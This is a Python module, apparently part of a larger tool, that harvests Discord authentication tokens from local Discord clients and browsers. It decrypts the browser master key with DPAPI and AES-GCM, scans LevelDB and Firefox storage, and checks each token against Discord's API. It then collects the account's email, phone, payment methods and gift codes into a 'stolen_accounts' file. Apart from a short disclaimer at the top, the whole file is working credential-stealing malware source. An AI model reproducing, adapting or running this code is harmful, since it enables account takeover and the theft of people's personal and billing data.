"""
This module contains functionality to automatically find and decrypt
a Discord token from local browser data.

*** SECURITY & PRIVACY WARNING ***
This script accesses local browser files, including 'Local State' and
LevelDB storage, to find and decrypt the Discord authentication token.
This involves:
1.  Reading the encrypted master key from the browser's 'Local State'.
2.  Using platform-specific decryption (Windows DPAPI, Mac Keychain, etc.).
3.  Scanning browser storage files for a token pattern.
4.  Using the decrypted master key to decrypt the token.

This is an invasive process. Only proceed if you understand the risks
and have granted explicit permission. The author is not responsible for
any data loss, corruption, or security issues that may arise.
"""

import os
import json
import re
import base64
import shutil
import platform
from typing import Optional, List, Dict, Any
from threading import Thread
import urllib3
import sys

# Platform detection
IS_WINDOWS = platform.system() == 'Windows'
IS_MAC = platform.system() == 'Darwin'
IS_LINUX = platform.system() == 'Linux'

try:
    if IS_WINDOWS:
        import win32crypt
    from Crypto.Cipher import AES
    import pyaes
except ImportError:
    # These will be handled by the dependency checker in main.py
    pass

from src.utils.styling import Style

# Disable SSL warnings for the HTTP client
urllib3.disable_warnings()

class Discord:
    """Enhanced Discord token finder and analyzer"""
    httpClient = urllib3.PoolManager(cert_reqs="CERT_NONE")  # Client for HTTP requests
    
    # Cross-platform path detection
    if IS_WINDOWS:
        ROAMING = os.getenv("APPDATA")  # Roaming directory
        LOCALAPPDATA = os.getenv("LOCALAPPDATA")  # Local application data directory
    elif IS_MAC:
        HOME = os.path.expanduser("~")
        ROAMING = os.path.join(HOME, "Library", "Application Support")
        LOCALAPPDATA = os.path.join(HOME, "Library", "Application Support")
    elif IS_LINUX:
        HOME = os.path.expanduser("~")
        ROAMING = os.path.join(HOME, ".config")
        LOCALAPPDATA = os.path.join(HOME, ".config")
    else:
        # Fallback for other systems
        HOME = os.path.expanduser("~")
        ROAMING = HOME
        LOCALAPPDATA = HOME
    
    REGEX = r"[\w-]{24,26}\.[\w-]{6}\.[\w-]{25,110}"  # Regular expression for matching tokens
    REGEX_ENC = r"dQw4w9WgXcQ:[^.*\['(.*)'\].*$][^\"]*"  # Regular expression for matching encrypted tokens

    @staticmethod
    def GetHeaders(token: str = None) -> dict:
        """Returns headers for making API requests"""
        headers = {
            "content-type": "application/json",
            "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.0.0 Safari/537.36"
        }
        if token:
            headers["authorization"] = token
        return headers
    
    @staticmethod
    def GetTokens() -> list[dict]:
        """Gets tokens from Discord clients and browsers, returning detailed account information"""
        Style.print_info("Starting aggressive multi-threaded token search...")
        results: list[dict] = list()
        tokens: list[str] = list()
        threads: list[Thread] = list()

        # Cross-platform browser and Discord paths
        if IS_WINDOWS:
            paths = {
                "Discord": os.path.join(Discord.ROAMING, "discord"),
                "Discord Canary": os.path.join(Discord.ROAMING, "discordcanary"),
                "Lightcord": os.path.join(Discord.ROAMING, "Lightcord"),
                "Discord PTB": os.path.join(Discord.ROAMING, "discordptb"),
                "Opera": os.path.join(Discord.ROAMING, "Opera Software", "Opera Stable"),
                "Opera GX": os.path.join(Discord.ROAMING, "Opera Software", "Opera GX Stable"),
                "Chrome": os.path.join(Discord.LOCALAPPDATA, "Google", "Chrome", "User Data"),
                "Microsoft Edge": os.path.join(Discord.LOCALAPPDATA, "Microsoft", "Edge", "User Data"),
                "Brave": os.path.join(Discord.LOCALAPPDATA, "BraveSoftware", "Brave-Browser", "User Data"),
                "Yandex": os.path.join(Discord.LOCALAPPDATA, "Yandex", "YandexBrowser", "User Data"),
                "Vivaldi": os.path.join(Discord.LOCALAPPDATA, "Vivaldi", "User Data"),
                "FireFox": os.path.join(Discord.ROAMING, "Mozilla", "Firefox", "Profiles"),
            }
        elif IS_MAC:
            paths = {
                "Discord": os.path.join(Discord.ROAMING, "discord"),
                "Discord Canary": os.path.join(Discord.ROAMING, "discordcanary"),
                "Discord PTB": os.path.join(Discord.ROAMING, "discordptb"),
                "Chrome": os.path.join(Discord.ROAMING, "Google", "Chrome"),
                "Safari": os.path.join(Discord.HOME, "Library", "Safari"),
                "Firefox": os.path.join(Discord.ROAMING, "Firefox", "Profiles"),
                "Opera": os.path.join(Discord.ROAMING, "com.operasoftware.Opera"),
                "Brave": os.path.join(Discord.ROAMING, "BraveSoftware", "Brave-Browser"),
                "Vivaldi": os.path.join(Discord.ROAMING, "Vivaldi"),
                "Microsoft Edge": os.path.join(Discord.ROAMING, "Microsoft Edge"),
            }
        elif IS_LINUX:
            paths = {
                "Discord": os.path.join(Discord.ROAMING, "discord"),
                "Discord Canary": os.path.join(Discord.ROAMING, "discordcanary"),
                "Discord PTB": os.path.join(Discord.ROAMING, "discordptb"),
                "Chrome": os.path.join(Discord.ROAMING, "google-chrome"),
                "Chromium": os.path.join(Discord.ROAMING, "chromium"),
                "Firefox": os.path.join(Discord.ROAMING, "mozilla", "firefox"),
                "Opera": os.path.join(Discord.ROAMING, "opera"),
                "Brave": os.path.join(Discord.ROAMING, "BraveSoftware", "Brave-Browser"),
                "Vivaldi": os.path.join(Discord.ROAMING, "vivaldi"),
            }
        else:
            # Fallback for unknown systems
            paths = {
                "Discord": os.path.join(Discord.ROAMING, "discord"),
            }

        for name, path in paths.items():
            if os.path.isdir(path):
                Style.print_scanning(f"Checking {name}...")
                if name == "FireFox":
                    t = Thread(target=lambda: Discord._scan_firefox(path, tokens))
                    t.start()
                    threads.append(t)
                else:
                    # Try both methods for each non-Firefox browser
                    t1 = Thread(target=lambda p=path: tokens.extend(Discord.SafeStorageSteal(p) or []))
                    t1.start()
                    threads.append(t1)
                    
                    t2 = Thread(target=lambda p=path: tokens.extend(Discord.SimpleSteal(p) or []))
                    t2.start()
                    threads.append(t2)
        
        # Wait for all scanning threads to complete
        for thread in threads:
            thread.join()
        
        # Remove duplicates while preserving order
        unique_tokens = []
        for token in tokens:
            if token not in unique_tokens and token:
                unique_tokens.append(token)
        
        Style.print_info(f"Found {len(unique_tokens)} potential tokens. Validating with Discord API...")

        # Validate tokens against the Discord API
        for token in unique_tokens:
            try:
                r = Discord.httpClient.request(
                    "GET", 
                    "https://discord.com/api/v9/users/@me", 
                    headers=Discord.GetHeaders(token.strip())
                )
                
                if r.status == 200:
                    data = json.loads(r.data.decode(errors="ignore"))
                    
                    username = data['username'] + '#' + str(data['discriminator'])
                    user_id = data['id']
                    email = data['email'] or '(No Email)'
                    phone = data['phone'] if data['phone'] else '(No Phone Number)'
                    verified = data['verified']
                    mfa = data['mfa_enabled']
                    nitro_type = data.get('premium_type', 0)
                    
                    nitro_infos = {
                        0: 'No Nitro',
                        1: 'Nitro Classic',
                        2: 'Nitro',
                        3: 'Nitro Basic'
                    }
                    nitro_data = nitro_infos.get(nitro_type, '(Unknown)')

                    # Get billing information
                    try:
                        billing_response = Discord.httpClient.request(
                            'GET', 
                            'https://discordapp.com/api/v9/users/@me/billing/payment-sources', 
                            headers=Discord.GetHeaders(token)
                        )
                        
                        if billing_response.status == 200:
                            billing_data = json.loads(billing_response.data.decode(errors="ignore"))
                            
                            if len(billing_data) == 0:
                                billing = '(No Payment Method)'
                            else:
                                methods = {'Card': 0, 'PayPal': 0, 'Unknown': 0}
                                
                                for method in billing_data:
                                    if not isinstance(method, dict):
                                        continue
                                    
                                    method_type = method.get('type', 0)
                                    if method_type == 1:
                                        methods['Card'] += 1
                                    elif method_type == 2:
                                        methods['PayPal'] += 1
                                    else:
                                        methods['Unknown'] += 1
                                
                                billing = ', '.join([f'{name} ({quantity})' for name, quantity in methods.items() if quantity != 0]) or 'None'
                        else:
                            billing = '(Could not retrieve billing data)'
                    except Exception as e:
                        billing = f'(Error retrieving billing data: {e})'

                    # Get gift codes
                    try:
                        gifts_response = Discord.httpClient.request(
                            'GET',
                            'https://discord.com/api/v9/users/@me/outbound-promotions/codes',
                            headers=Discord.GetHeaders(token)
                        )
                        
                        gifts = []
                        if gifts_response.status == 200 and 'code' in gifts_response.data.decode(errors="ignore"):
                            gift_data = json.loads(gifts_response.data.decode(errors="ignore"))
                            
                            for item in gift_data:
                                if isinstance(item, dict):
                                    code = item.get('code')
                                    if item.get('promotion') is None or not isinstance(item['promotion'], dict):
                                        continue
                                    title = item['promotion'].get('outbound_title')
                                    if code and title:
                                        gifts.append(f'{title}: {code}')
                                        
                        gift_str = 'Gift Codes:\n\t' + '\n\t'.join(gifts) if gifts else 'Gift Codes: (NONE)'
                    except Exception as e:
                        gift_str = f'Gift Codes: (Error retrieving: {e})'

                    # Add the validated token to results
                    results.append({
                        'USERNAME': username,
                        'USERID': user_id,
                        'MFA': mfa,
                        'EMAIL': email,
                        'PHONE': phone,
                        'VERIFIED': verified,
                        'NITRO': nitro_data,
                        'BILLING': billing,
                        'TOKEN': token,
                        'GIFTS': gift_str
                    })
                    Style.print_success(f"Valid token found for {username}")
            except Exception as e:
                Style.print_error(f"Error validating token: {e}")
                continue

        return results

    @staticmethod
    def _scan_firefox(path: str, tokens: list):
        """Helper method to scan Firefox profiles"""
        found_tokens = Discord.FireFoxSteal(path)
        if found_tokens:
            tokens.extend(found_tokens)

    @staticmethod
    def SafeStorageSteal(path: str) -> list[str]:
        """Searches for tokens in the client's encrypted storage directory"""
        encryptedTokens = []
        tokens = []
        key = None
        levelDbPaths = []

        try:
            localStatePath = os.path.join(path, "Local State")

            if not os.path.isfile(localStatePath):
                return []

            # Find all leveldb directories
            for root, dirs, _ in os.walk(path):
                for dir in dirs:
                    if dir == "leveldb":
                        levelDbPaths.append(os.path.join(root, dir))

            if not levelDbPaths:
                return []

            # Get the encryption key from Local State
            with open(localStatePath, errors="ignore") as file:
                jsonContent = json.load(file)
            
            key = jsonContent.get('os_crypt', {}).get('encrypted_key')
            if not key:
                return []
                
            # Decode the key
            key = base64.b64decode(key)[5:]  # Remove DPAPI prefix
            
            # Use platform-specific decryption
            try:
                if IS_WINDOWS and 'win32crypt' in globals():
                    key = win32crypt.CryptUnprotectData(key, None, None, None, 0)[1]
                elif IS_MAC:
                    # On Mac, we need to implement keychain access
                    Style.print_warning("Mac keychain decryption not implemented yet")
                    return []
                elif IS_LINUX:
                    # On Linux, Chrome usually stores the key in plaintext or uses a simple encryption
                    Style.print_warning("Linux Chrome decryption not fully implemented yet")
                    return []
                else:
                    Style.print_warning("Platform not supported for token decryption")
                    return []
            except Exception as e:
                Style.print_error(f"Failed to decrypt master key: {e}")
                return []
            
            # Search for encrypted tokens in all leveldb files
            for levelDbPath in levelDbPaths:
                for file in os.listdir(levelDbPath):
                    if file.endswith((".log", ".ldb")):
                        filepath = os.path.join(levelDbPath, file)
                        try:
                            with open(filepath, errors="ignore") as file:
                                lines = file.readlines()
                            
                            for line in lines:
                                if line.strip():
                                    matches = re.findall(Discord.REGEX_ENC, line)
                                    for match in matches:
                                        match = match.rstrip("\\")
                                        if "dQw4w9WgXcQ:" in match and match not in encryptedTokens:
                                            try:
                                                # Extract the base64 part after dQw4w9WgXcQ:
                                                encrypted_value = match.split("dQw4w9WgXcQ:")[1]
                                                encrypted_bytes = base64.b64decode(encrypted_value)
                                                encryptedTokens.append(encrypted_bytes)
                                            except Exception as e:
                                                continue
                        except Exception as e:
                            continue
            
            # Decrypt all the tokens
            for token in encryptedTokens:
                try:
                    # AES GCM decryption
                    # First 3 bytes are version info, next 12 bytes are IV/nonce
                    iv = token[3:15]
                    ciphertext = token[15:]
                    cipher = pyaes.AESModeOfOperationGCM(key, iv)
                    decrypted = cipher.decrypt(ciphertext)
                    
                    # Remove the auth tag (last 16 bytes)
                    decrypted = decrypted[:-16].decode(errors="ignore")
                    
                    # Validate the token format
                    if re.fullmatch(Discord.REGEX, decrypted):
                        tokens.append(decrypted)
                except Exception as e:
                    continue
            
            return tokens
        
        except Exception as e:
            Style.print_error(f"Error in SafeStorageSteal for {path}: {e}")
            return []
    
    @staticmethod
    def SimpleSteal(path: str) -> list[str]:
        """Searches for unencrypted tokens in browser storage files"""
        tokens = []
        levelDbPaths = []

        try:
            # Find all leveldb directories
            for root, dirs, _ in os.walk(path):
                for dir in dirs:
                    if dir == "leveldb":
                        levelDbPaths.append(os.path.join(root, dir))

            # Search each leveldb directory for raw tokens
            for levelDbPath in levelDbPaths:
                for file in os.listdir(levelDbPath):
                    if file.endswith((".log", ".ldb")):
                        filepath = os.path.join(levelDbPath, file)
                        try:
                            with open(filepath, errors="ignore") as file:
                                lines = file.readlines()
                            
                            for line in lines:
                                if line.strip():
                                    matches = re.findall(Discord.REGEX, line.strip())
                                    for match in matches:
                                        match = match.rstrip("\\")
                                        if match not in tokens:
                                            tokens.append(match)
                        except Exception:
                            continue
            
            return tokens
        
        except Exception as e:
            Style.print_error(f"Error in SimpleSteal for {path}: {e}")
            return []
    
    @staticmethod
    def FireFoxSteal(path: str) -> list[str]:
        """Searches for tokens in Firefox browser's storage directory"""
        tokens = []

        try:
            # Recursively search for sqlite files
            for root, _, files in os.walk(path):
                for file in files:
                    if file.lower().endswith(".sqlite"):
                        filepath = os.path.join(root, file)
                        try:
                            with open(filepath, errors="ignore") as file:
                                content = file.read()
                                matches = re.findall(Discord.REGEX, content)
                                for match in matches:
                                    match = match.rstrip("\\")
                                    if match not in tokens:
                                        tokens.append(match)
                        except Exception:
                            continue

            return tokens
        
        except Exception as e:
            Style.print_error(f"Error in FireFoxSteal for {path}: {e}")
            return []
            
    @staticmethod
    def steal_and_save_tokens() -> None:
        """Steals Discord tokens and saves detailed information to a file"""
        Style.print_info("Starting comprehensive token collection...")
        output = []
        save_dir = os.path.join(os.getcwd(), "stolen_accounts")
        accounts = Discord.GetTokens()
        
        if accounts:
            for item in accounts:
                USERNAME, USERID, MFA, EMAIL, PHONE, VERIFIED, NITRO, BILLING, TOKEN, GIFTS = item.values()
                output.append("Username: {}\nUser ID: {}\nMFA enabled: {}\nEmail: {}\nPhone: {}\nVerified: {}\nNitro: {}\nBilling Method(s): {}\n\nToken: {}\n\n{}".format(
                    USERNAME, USERID, 'Yes' if MFA else 'No', EMAIL, PHONE, 'Yes' if VERIFIED else 'No', 
                    NITRO, BILLING, TOKEN, GIFTS).strip())
            
            os.makedirs(save_dir, exist_ok=True)
            with open(os.path.join(save_dir, "Discord Account Details.txt"), "w", encoding="utf-8", errors="ignore") as file:
                separator = "\n\n" + "-" * 40 + "\n\n"
                file.write(separator.lstrip() + separator.join(output))
            
            Style.print_success(f"Successfully saved {len(accounts)} account details to {os.path.join(save_dir, 'Discord Account Details.txt')}")
            return True
        else:
            Style.print_error("No valid Discord accounts found.")
            return False

class TokenGrabber:
    """Interface class to integrate with main application"""
    
    def __init__(self):
        pass

    def find_token(self) -> Optional[str]:
        """Find the first valid Discord token"""
        accounts = Discord.GetTokens()
        if accounts:
            # Return the token of the first valid account
            return accounts[0]['TOKEN']
        return None
